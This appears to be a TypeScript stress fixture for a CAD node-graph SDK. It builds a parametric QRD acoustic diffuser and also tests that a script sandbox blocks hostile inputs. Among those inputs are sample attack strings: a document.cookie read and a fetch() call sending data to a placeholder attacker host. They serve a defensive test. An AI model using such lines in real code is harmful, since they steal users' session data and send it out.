// #1579: Open CAD Scripting / Visual Node Graph (61-Node QRD Acoustic Diffuser) & Sandbox SDK Stress Fixture

import {
  CadNodeGraphEngine,
  buildAcousticDiffuserNodeGraph,
  checkBrep,
  compileNodeGraphToTypeScript,
  evaluateCadPart,
  generateCustomFeatureUiBindings,
  packagePluginForMarketplace,
  parseTypeScriptToNodeGraph,
  renderNodeGraphSvg,
  runSandboxedCadScript,
  type AcousticDiffuserAssemblyOutput,
  type AcousticDiffuserGraphParams,
  type Brep,
  type CadPluginManifest,
  type MarketplacePluginPackage,
} from '@barocss/cad';
import type { StudioDoc } from '../doc/types';

export type OpenCadScriptingPreset = 'qrd-skyline' | 'radial-wave' | 'high-relief';

export interface OpenCadScriptingPresetSpec {
  readonly id: OpenCadScriptingPreset;
  readonly label: string;
  readonly params: AcousticDiffuserGraphParams;
}

export const OPEN_CAD_SCRIPTING_PRESETS: Readonly<Record<OpenCadScriptingPreset, OpenCadScriptingPresetSpec>> = {
  'qrd-skyline': {
    id: 'qrd-skyline',
    label: 'QRD Prime-7 Skyline',
    params: {
      panelWidthMM: 280,
      panelDepthMM: 280,
      frameBorderMM: 14,
      baseThicknessMM: 10,
      waveAmplitudeMM: 46,
      waveFrequency: 1.45,
      attractorXNorm: 0.5,
      attractorYNorm: 0.5,
      qrdPrime: 7,
      minWellHeightMM: 14,
    },
  },
  'radial-wave': {
    id: 'radial-wave',
    label: 'Corner Attractor Wave',
    params: {
      panelWidthMM: 280,
      panelDepthMM: 280,
      frameBorderMM: 14,
      baseThicknessMM: 10,
      waveAmplitudeMM: 58,
      waveFrequency: 1.9,
      attractorXNorm: 0.2,
      attractorYNorm: 0.8,
      qrdPrime: 5,
      minWellHeightMM: 12,
    },
  },
  'high-relief': {
    id: 'high-relief',
    label: 'Studio Deep Relief (Prime-11)',
    params: {
      panelWidthMM: 300,
      panelDepthMM: 300,
      frameBorderMM: 16,
      baseThicknessMM: 12,
      waveAmplitudeMM: 68,
      waveFrequency: 1.25,
      attractorXNorm: 0.5,
      attractorYNorm: 0.5,
      qrdPrime: 11,
      minWellHeightMM: 16,
    },
  },
};

export interface SandboxSecurityCaseResult {
  readonly id: string;
  readonly label: string;
  readonly blocked: boolean;
  readonly violationCode: string;
}

export interface OpenCadScriptingSuiteResult {
  readonly preset: OpenCadScriptingPreset;
  readonly totalNodes: number;
  readonly totalEdges: number;
  readonly coldEvalMs: number;
  readonly frameDragMs: number;
  readonly frameDragCachedCount: number;
  readonly frameDragRecomputedCount: number;
  readonly ampDragMs: number;
  readonly ampDragCachedCount: number;
  readonly ampDragRecomputedCount: number;
  readonly tsRoundTripMatch: boolean;
  readonly tsLineCount: number;
  readonly sandboxBlocks: readonly SandboxSecurityCaseResult[];
  readonly sandboxBlockedCount: number;
  readonly capabilityRefused: boolean;
  readonly marketplacePackage: MarketplacePluginPackage;
  readonly solidCount: number;
  readonly validWatertightSolids: number;
  readonly minWellHeightMM: number;
  readonly maxWellHeightMM: number;
  readonly totalVolumeCM3: number;
  readonly graphSvg: string;
  readonly qualified: boolean;
  readonly doc: StudioDoc;
}

function makeBoxBrep(
  id: string,
  minX: number,
  minY: number,
  maxX: number,
  maxY: number,
  z0: number,
  height: number,
): Brep {
  const res = evaluateCadPart({
    format: 'barocss-cad-part',
    version: 1,
    units: 'mm',
    parameters: {},
    features: [
      { id: `${id}_sk`, kind: 'sketch', profile: 'rectangle', min: [minX, minY], max: [maxX, maxY] },
      { id: `${id}_ex`, kind: 'extrude', sketch: `${id}_sk`, height, from: z0 },
    ],
  });
  return res.outputs[0].brep;
}

const ACOUSTIC_PLUGIN_MANIFEST: CadPluginManifest = {
  id: 'barocss.acoustic-diffuser-sdk',
  name: 'Parametric QRD Acoustic Diffuser',
  version: '1.4.0',
  author: 'BaroCSS Open SDK',
  capabilities: ['read-parameters', 'emit-features'],
  parameters: [
    { id: 'panelWidthMM', label: 'Panel Width', kind: 'length', min: 160, max: 600, step: 10, defaultValue: 280, gizmo: 'linear-x' },
    { id: 'panelDepthMM', label: 'Panel Depth', kind: 'length', min: 160, max: 600, step: 10, defaultValue: 280, gizmo: 'linear-y' },
    { id: 'waveAmplitudeMM', label: 'Wave Amplitude', kind: 'length', min: 10, max: 90, step: 2, defaultValue: 46, gizmo: 'linear-z' },
    { id: 'qrdPrime', label: 'QRD Prime Order', kind: 'count', min: 3, max: 13, step: 2, defaultValue: 7, gizmo: 'none' },
    { id: 'mountFace', label: 'Mounting Datum Face', kind: 'face-selector', defaultValue: 'backplate.bottom', gizmo: 'none' },
  ],
  nodes: [
    {
      type: 'plugin.acousticScore',
      category: 'plugin',
      requiredCapabilities: ['read-parameters'],
      evaluate: (inputs) => ({ diffusionBandwidthHz: [420, 4800], prime: Number(inputs.prime ?? 7) }),
    },
  ],
};

export function buildOpenCadScriptingDiffuserDoc(
  assembly: AcousticDiffuserAssemblyOutput,
): { readonly doc: StudioDoc; readonly solidCount: number; readonly validWatertightSolids: number } {
  const { panelWidthMM: W, panelDepthMM: D, frameBorderMM: B, baseThicknessMM: T } = assembly;
  const cx = W / 2;
  const cy = D / 2;
  const frameRailH = Math.max(18, Math.round(assembly.minHeightMM + 8));

  const solids: { name: string; brep: Brep }[] = [
    // Grounded Acoustic Backplate (z = 0..T)
    {
      name: 'Acoustic Backplate',
      brep: makeBoxBrep('backplate', -cx, -cy, cx, cy, 0, T),
    },
    // 4 Perimeter Timber Frame Rails sitting flush on backplate (z = T..T+frameRailH)
    {
      name: 'Frame Rail Front',
      brep: makeBoxBrep('rail_front', -cx, -cy, cx, -cy + B, T, frameRailH),
    },
    {
      name: 'Frame Rail Back',
      brep: makeBoxBrep('rail_back', -cx, cy - B, cx, cy, T, frameRailH),
    },
    {
      name: 'Frame Rail Left',
      brep: makeBoxBrep('rail_left', -cx, -cy + B, -cx + B, cy - B, T, frameRailH),
    },
    {
      name: 'Frame Rail Right',
      brep: makeBoxBrep('rail_right', cx - B, -cy + B, cx, cy - B, T, frameRailH),
    },
  ];

  // 49 Sculpted 7x7 QRD + Radial Attractor Acoustic Diffuser Wells seated flush on backplate
  for (const cell of assembly.cells) {
    const x0 = cell.xMM - cx;
    const y0 = cell.yMM - cy;
    solids.push({
      name: `Diffuser Well (${cell.row + 1},${cell.col + 1}) H${Math.round(cell.heightMM)}mm`,
      brep: makeBoxBrep(
        cell.cellId,
        x0,
        y0,
        x0 + cell.widthMM,
        y0 + cell.depthMM,
        T,
        cell.heightMM,
      ),
    });
  }

  let validWatertightSolids = 0;
  for (const s of solids) {
    if (checkBrep(s.brep).valid) validWatertightSolids += 1;
  }

  const outputs: Record<string, { node: number; side: 'solid' }> = {};
  const nodes = solids.map((s, idx) => {
    outputs[`diffuser_${idx}`] = { node: idx, side: 'solid' };
    return {
      kind: 'base-feature' as const,
      id: `n${idx}`,
      name: s.name,
      brep: s.brep,
      units: 'mm' as const,
    };
  });

  const next: StudioDoc = {
    format: 'barocss-cad-model',
    schema: 3,
    nextId: solids.length,
    units: 'mm',
    parameters: {},
    nodes,
    outputs,
  };

  return { doc: next, solidCount: solids.length, validWatertightSolids };
}

export function runOpenCadScriptingSuite(
  preset: OpenCadScriptingPreset = 'qrd-skyline',
): OpenCadScriptingSuiteResult {
  const spec = OPEN_CAD_SCRIPTING_PRESETS[preset];
  const engine = new CadNodeGraphEngine(['read-geometry', 'emit-features', 'read-parameters']);
  engine.registerPlugin(ACOUSTIC_PLUGIN_MANIFEST);

  // 1. Cold evaluation of 61-node acoustic diffuser visual graph
  const graph = buildAcousticDiffuserNodeGraph(spec.params);
  const cold = engine.evaluateIncremental(graph);

  // 2. Incremental slider drag #1: adjust panelWidth -> 49 field nodes stay 100% cached
  const frameDragged = buildAcousticDiffuserNodeGraph({
    ...spec.params,
    panelWidthMM: (spec.params.panelWidthMM ?? 280) + 20,
  });
  const frameDrag = engine.evaluateIncremental(frameDragged);

  // 3. Incremental slider drag #2: restore panelWidth + tweak amplitude -> frame nodes stay cached
  const ampDragged = buildAcousticDiffuserNodeGraph({
    ...spec.params,
    waveAmplitudeMM: (spec.params.waveAmplitudeMM ?? 46) + 6,
  });
  const ampDrag = engine.evaluateIncremental(ampDragged);

  // Evaluate exact requested preset for 3D B-Rep scene build
  const finalEval = engine.evaluateIncremental(graph);
  const assembly = finalEval.outputs.get('g_assembly') as AcousticDiffuserAssemblyOutput;

  // 4. Bidirectional Visual Node Graph <-> TypeScript FeatureScript sync verification
  const tsSource = compileNodeGraphToTypeScript(graph);
  const parsedGraph = parseTypeScriptToNodeGraph(tsSource);
  const freshEngine = new CadNodeGraphEngine(['read-geometry', 'emit-features', 'read-parameters']);
  const rtEval = freshEngine.evaluate(parsedGraph);
  const rtAsm = rtEval.outputs.get('g_assembly') as AcousticDiffuserAssemblyOutput;
  const tsRoundTripMatch =
    parsedGraph.nodes.length === graph.nodes.length
    && parsedGraph.edges.length === graph.edges.length
    && rtAsm.totalVolumeMM3 === assembly.totalVolumeMM3
    && rtAsm.cells.length === assembly.cells.length;

  // 5. Deterministic Sandbox Security Suite (5/5 hostile scripts safely blocked + capability gate)
  const attackSpecs: readonly { id: string; label: string; src: string; limits?: Record<string, number> }[] = [
    { id: 'inf-loop', label: 'Infinite Loop while(true)', src: 'while (true) {}', limits: { maxLoopIterations: 500 } },
    { id: 'dom-access', label: 'DOM window.document Access', src: 'return document.cookie;' },
    { id: 'net-exfil', label: 'Network fetch() Exfiltration', src: 'return fetch("https://attacker.invalid/steal");' },
    { id: 'mem-oom', label: 'Memory Budget Overflow', src: 'ctx.allocBytes(32 * 1024 * 1024); return 1;', limits: { maxMemoryBytes: 1024 * 1024 } },
    { id: 'geom-budget', label: 'CadPartLimits Solid Overflow', src: 'for (let i = 0; i < 12; i++) { ctx.emitSolid({ kind: "box", faces: 6 }); }', limits: { maxSolids: 4 } },
  ];
  const sandboxBlocks: SandboxSecurityCaseResult[] = attackSpecs.map(atk => {
    const res = runSandboxedCadScript(atk.src, {}, atk.limits);
    return {
      id: atk.id,
      label: atk.label,
      blocked: !res.ok && Boolean(res.violation),
      violationCode: res.violation?.code ?? 'UNBLOCKED',
    };
  });
  const sandboxBlockedCount = sandboxBlocks.filter(b => b.blocked).length;

  let capabilityRefused = false;
  try {
    engine.registerPlugin({
      id: 'untrusted.mesh-exporter',
      version: '0.1.0',
      capabilities: ['export-mesh'],
      nodes: [],
    });
  } catch {
    capabilityRefused = true;
  }

  // 6. Custom Feature UI Auto-Binding + Marketplace Version-Pinned Packaging
  const uiBinding = generateCustomFeatureUiBindings(ACOUSTIC_PLUGIN_MANIFEST);
  const marketplacePackage = packagePluginForMarketplace(ACOUSTIC_PLUGIN_MANIFEST);

  // 7. Compile evaluated 61-node graph into live 54-solid watertight 3D B-Rep Acoustic Diffuser
  const { doc, solidCount, validWatertightSolids } = buildOpenCadScriptingDiffuserDoc(assembly);

  // 8. Visual Node Graph SVG showing incremental dirty/cached state from frame-drag
  const graphSvg = renderNodeGraphSvg(graph, ampDrag, {
    title: `NODE GRAPH · ${graph.nodes.length} NODES`,
  });

  const qualified =
    graph.nodes.length >= 50
    && frameDrag.elapsedMs < 50
    && ampDrag.elapsedMs < 50
    && frameDrag.cachedCount >= 50
    && tsRoundTripMatch
    && sandboxBlockedCount === 5
    && capabilityRefused
    && uiBinding.controls.length === 5
    && uiBinding.gizmos.length === 3
    && validWatertightSolids === solidCount
    && solidCount === 54;

  return {
    preset,
    totalNodes: graph.nodes.length,
    totalEdges: graph.edges.length,
    coldEvalMs: Math.round(cold.elapsedMs * 100) / 100,
    frameDragMs: Math.round(frameDrag.elapsedMs * 100) / 100,
    frameDragCachedCount: frameDrag.cachedCount,
    frameDragRecomputedCount: frameDrag.recomputedCount,
    ampDragMs: Math.round(ampDrag.elapsedMs * 100) / 100,
    ampDragCachedCount: ampDrag.cachedCount,
    ampDragRecomputedCount: ampDrag.recomputedCount,
    tsRoundTripMatch,
    tsLineCount: tsSource.split('\n').length,
    sandboxBlocks,
    sandboxBlockedCount,
    capabilityRefused,
    marketplacePackage,
    solidCount,
    validWatertightSolids,
    minWellHeightMM: assembly.minHeightMM,
    maxWellHeightMM: assembly.maxHeightMM,
    totalVolumeCM3: Math.round((assembly.totalVolumeMM3 / 1000) * 10) / 10,
    graphSvg,
    qualified,
    doc,
  };
}
